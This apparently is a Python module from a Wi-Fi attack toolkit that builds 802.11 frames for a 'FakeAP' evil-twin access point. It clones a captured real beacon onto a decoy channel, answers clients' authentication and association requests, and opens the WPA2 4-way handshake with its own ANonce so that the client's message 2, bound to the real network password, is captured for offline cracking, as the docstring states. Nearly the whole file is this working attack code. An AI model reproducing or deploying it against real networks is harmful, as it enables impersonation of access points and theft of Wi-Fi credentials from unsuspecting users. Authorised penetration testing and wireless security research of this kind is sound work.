"""AP-side 802.11 response builders for the FakeAP responder (802.11 spec, no I/O).

``beacon_clone`` builds the twin's beacon from a captured one; ``auth_resp`` / ``assoc_resp`` / ``eapol_m1`` answer auth/assoc then open the 4-way with
our ANonce so the client's M2 (its MIC binds the real PSK) is captured.
"""
import struct
from dataclasses import dataclass
from enum import StrEnum
from typing import Optional

from wifit3.dot11.chan import is_dfs_channel
from wifit3.dot11.ie import ds_param_ie, ext_rates_ie, iter_information_elements, rates_ie, ssid_ie
from wifit3.dot11.eapol import data_header, eapol_key, LLC_SNAP_EAPOL
from wifit3.dot11.mac import BROADCAST_MAC, mac_header
from wifit3.dot11.rsn import CIPHER_CCMP, parse_rsn_element

_CAP_ESS_PRIVACY = 0x0011
_BEACON_HEAD = 36               # 24B MAC header + 12B fixed (timestamp, interval, capability)
_CAPABILITY_OFFSET = 34
_ELEMID_SSID = 0x00
_ELEMID_SUPP_RATES = 0x01
_ELEMID_COUNTRY = 0x07
_ELEMID_POWER_CONSTRAINT = 0x20
_ELEMID_TPC_REPORT = 0x23
_ELEMID_EXT_RATES = 0x32        # 50 Extended Supported Rates
_ELEMID_RSN = 0x30
_ELEMID_HT_OP = 0x3D           # 61 HT Operation (primary channel + secondary-channel offset)
_ELEMID_VHT_OP = 0xC0          # 192 VHT Operation (channel width + center-frequency segments)
_ELEMID_HT_CAP = 0x2D           # 45 HT Capabilities
_ELEMID_EXT = 0xFF
_ELEMID_VENDOR = 0xDD
_WMM_OUI_TYPE = b"\x00\x50\xf2\x02"
_AID_FIELD_BITS = 0xC000        # 802.11: the AID field's two MSBs are set
_ELEMID_RM_ENABLED_CAP = 0x46   # 70
_ELEMID_VHT_CAP = 0xBF          # 191
_ELEMID_EXT_CAP = 0x7F          # 127 Extended Capabilities
_EXTID_HE_CAP = 35
_EXTID_HE_OP = 36
_EXTID_BSS_COLOR_CCA = 42
_EXTID_SPATIAL_REUSE = 39
_EXTID_MU_EDCA = 38
_EXTID_EHT_CAP = 108
_EXTID_EHT_OP = 106
# (Element ID, Element ID Extension) a (re)assoc response copies from the twin beacon, in hostapd's
# send_assoc_resp order.
_ASSOC_RESP_ELEMENTS = (
    (_ELEMID_SUPP_RATES, None), (_ELEMID_EXT_RATES, None), (_ELEMID_RM_ENABLED_CAP, None),
    (_ELEMID_HT_CAP, None), (_ELEMID_HT_OP, None),
    (_ELEMID_VHT_CAP, None), (_ELEMID_VHT_OP, None),
    (_ELEMID_EXT, _EXTID_HE_CAP), (_ELEMID_EXT, _EXTID_HE_OP), (_ELEMID_EXT, _EXTID_BSS_COLOR_CCA),
    (_ELEMID_EXT, _EXTID_SPATIAL_REUSE), (_ELEMID_EXT, _EXTID_MU_EDCA), (_ELEMID_EXT_CAP, None),
    (_ELEMID_EXT, _EXTID_EHT_CAP), (_ELEMID_EXT, _EXTID_EHT_OP),
)
_M1_KEY_INFO = 0x008A          # Pairwise + Key ACK + key descriptor version 2 (HMAC-SHA1, PSK)
_CCMP_KEY_LEN = 16
_CAP_ESS = 0x0001
_CAP_PRIVACY = 0x0010
_CAP_SHORT_PREAMBLE = 0x0020
_CAP_SPECTRUM_MANAGEMENT = 0x0100
_CAP_SHORT_SLOT_TIME = 0x0400
_BEACON_INTERVAL_TU = 100
_TIM = bytes.fromhex("050400010000")             # DTIM count 0, period 1, no buffered traffic
_ERP = bytes.fromhex("2a0100")
_RSN_HEAD = bytes.fromhex("30140100000fac")       # version 1, group cipher OUI
_RSN_TAIL = bytes.fromhex("0100000fac040100000fac020000")   # CCMP pairwise, PSK AKM, PMF off
_HT_CAPABILITIES = bytes.fromhex("2d1a0c0000ff" + "00" * 22)  # SMPS disabled, 20 MHz, MCS 0-7
_HT_OPERATION_LEN = 22
_WMM_PARAMETER = bytes.fromhex("dd180050f20201010000" "03a40000" "27a40000" "42435e00" "62322f00")


class Encryption(StrEnum):
    OPEN = "open"          # no RSN element, Privacy 0
    WPA2_PSK = "wpa2-psk"  # RSN: CCMP pairwise, PSK AKM, PMF off


@dataclass(frozen=True)
class BssConfig:
    """The BSS a beacon / probe response advertises. ``country``, ``power_constraint`` and
    ``tpc_report`` are whole elements from the target, or b"" when it sent none."""
    bssid: bytes
    ssid: bytes
    channel: int
    encryption: Encryption
    group_cipher: int = CIPHER_CCMP  # ignored when OPEN
    country: bytes = b""
    power_constraint: bytes = b""
    tpc_report: bytes = b""


def build_beacon(bss: BssConfig, tsf: int) -> bytes:
    """Beacon for ``bss`` with timestamp ``tsf`` (µs); the driver stamps the sequence number."""
    return (mac_header(b"\x80\x00", BROADCAST_MAC, bss.bssid, bss.bssid)
            + _fixed_fields(bss, tsf) + _elements(bss, tim=True))


def build_probe_response(bss: BssConfig, client: bytes, tsf: int) -> bytes:
    """Probe response to ``client``: the beacon's fields and elements, minus TIM."""
    return (mac_header(b"\x50\x00", client, bss.bssid, bss.bssid)
            + _fixed_fields(bss, tsf) + _elements(bss, tim=False))


def _fixed_fields(bss: BssConfig, tsf: int) -> bytes:
    capability = _CAP_ESS
    if bss.encryption is not Encryption.OPEN:
        capability |= _CAP_PRIVACY
    if bss.channel <= 14:
        capability |= _CAP_SHORT_PREAMBLE | _CAP_SHORT_SLOT_TIME
    if is_dfs_channel(bss.channel):
        capability |= _CAP_SPECTRUM_MANAGEMENT
    return struct.pack("<QHH", tsf, _BEACON_INTERVAL_TU, capability)


def _elements(bss: BssConfig, tim: bool) -> bytes:
    elements = ssid_ie(bss.ssid) + rates_ie(bss.channel)
    if bss.channel <= 14:
        elements += ds_param_ie(bss.channel)
    if tim:
        elements += _TIM
    elements += bss.country + bss.power_constraint + bss.tpc_report
    if bss.channel <= 14:
        elements += _ERP
    elements += ext_rates_ie(bss.channel)
    if bss.encryption is Encryption.WPA2_PSK:
        elements += _RSN_HEAD + bytes([bss.group_cipher]) + _RSN_TAIL
    elements += _HT_CAPABILITIES
    elements += bytes([0x3D, _HT_OPERATION_LEN, bss.channel]) + bytes(_HT_OPERATION_LEN - 1)
    elements += _WMM_PARAMETER
    return elements


def _resp_header(fc: bytes, bssid: bytes, client: bytes) -> bytes:
    return mac_header(fc, client, bssid, bssid)


def auth_resp(bssid: bytes, client: bytes, algorithm: int = 0, status: int = 0) -> bytes:
    """Authentication response: ``algorithm``, sequence 2, ``status``."""
    return _resp_header(b"\xb0\x00", bssid, client) + struct.pack("<HHH", algorithm, 2, status)


def assoc_resp(bssid: bytes, client: bytes, aid: int = 1, channel: int = 1, status: int = 0,
               reassoc: bool = False, twin_beacon: bytes = b"") -> bytes:
    """(Re)Association Response: ``twin_beacon``'s capability (+ESS+Privacy), ``status``, AID, then
    its rates and HT/VHT/HE/EHT/WMM elements; band-aware rates for ``channel`` if it has none."""
    capability = _CAP_ESS_PRIVACY
    if len(twin_beacon) >= _BEACON_HEAD:
        capability |= struct.unpack_from("<H", twin_beacon, _CAPABILITY_OFFSET)[0]
    body = (struct.pack("<HHH", capability, status, aid | _AID_FIELD_BITS)
            + _assoc_resp_elements(twin_beacon, channel))
    return _resp_header(b"\x30\x00" if reassoc else b"\x10\x00", bssid, client) + body


def _assoc_resp_elements(twin_beacon: bytes, channel: int) -> bytes:
    found: dict[tuple[int, Optional[int]], bytes] = {}
    wmm = b""
    for tag_id, body, elem in iter_information_elements(twin_beacon, _BEACON_HEAD):
        if tag_id == _ELEMID_VENDOR and body[:4] == _WMM_OUI_TYPE:
            wmm = elem
        elif tag_id == _ELEMID_EXT and body:
            found[(tag_id, body[0])] = elem
        else:
            found[(tag_id, None)] = elem
    if (_ELEMID_SUPP_RATES, None) not in found and (_ELEMID_EXT_RATES, None) not in found:
        found[(_ELEMID_SUPP_RATES, None)] = rates_ie(channel)
        found[(_ELEMID_EXT_RATES, None)] = ext_rates_ie(channel)
    return b"".join(found.get(key, b"") for key in _ASSOC_RESP_ELEMENTS) + wmm


def eapol_m1(bssid: bytes, client: bytes, anonce: bytes, replay: int = 1) -> bytes:
    """4-way message 1 (AP->client): our ANonce, no MIC."""
    payload = eapol_key(key_info=_M1_KEY_INFO, key_len=_CCMP_KEY_LEN, replay=replay, nonce=anonce)
    return data_header(to_ds=False, bssid=bssid, client=client) + LLC_SNAP_EAPOL + payload


def parse_bss_config(frame: bytes, channel: int, bssid: Optional[bytes] = None, *,
                     encryption: Encryption, ssid: Optional[bytes] = None) -> BssConfig:
    """The BSS that ``frame`` advertises, but on ``channel`` under ``encryption``.
    ``bssid`` and ``ssid`` (b"" = hidden) default to the frame's."""
    if len(frame) < _BEACON_HEAD:
        raise ValueError(f"frame too short to parse: {len(frame)} bytes")
    target_ssid = b""
    group_cipher = CIPHER_CCMP
    country = b""
    power_constraint = b""
    tpc_report = b""
    for tag_id, body, elem in iter_information_elements(frame, _BEACON_HEAD):
        if tag_id == _ELEMID_SSID:
            target_ssid = body
        elif tag_id == _ELEMID_COUNTRY:
            country = elem
        elif tag_id == _ELEMID_POWER_CONSTRAINT:
            power_constraint = elem
        elif tag_id == _ELEMID_TPC_REPORT:
            tpc_report = elem
        elif tag_id == _ELEMID_RSN:
            rsn = parse_rsn_element(body)
            if rsn is not None and rsn.group_cipher_suite is not None:
                group_cipher = rsn.group_cipher_suite
    return BssConfig(
        bssid=frame[16:22] if bssid is None else bssid,
        ssid=target_ssid if ssid is None else ssid,
        channel=channel, encryption=encryption, group_cipher=group_cipher, country=country,
        power_constraint=power_constraint, tpc_report=tpc_report)


def beacon_clone(real_beacon: bytes, decoy_channel: int, bssid: Optional[bytes] = None, *,
                 encryption: Encryption, ssid: Optional[bytes] = None,
                 tsf: Optional[int] = None) -> bytes:
    """The twin of ``real_beacon`` on ``decoy_channel`` under ``encryption``, via ``build_beacon``.
    ``bssid``, ``ssid`` (b"" = hidden) and ``tsf`` default to the target's."""
    bss = parse_bss_config(real_beacon, decoy_channel, bssid, encryption=encryption, ssid=ssid)
    if tsf is None:
        tsf = int.from_bytes(real_beacon[24:32], "little")
    return build_beacon(bss, tsf)
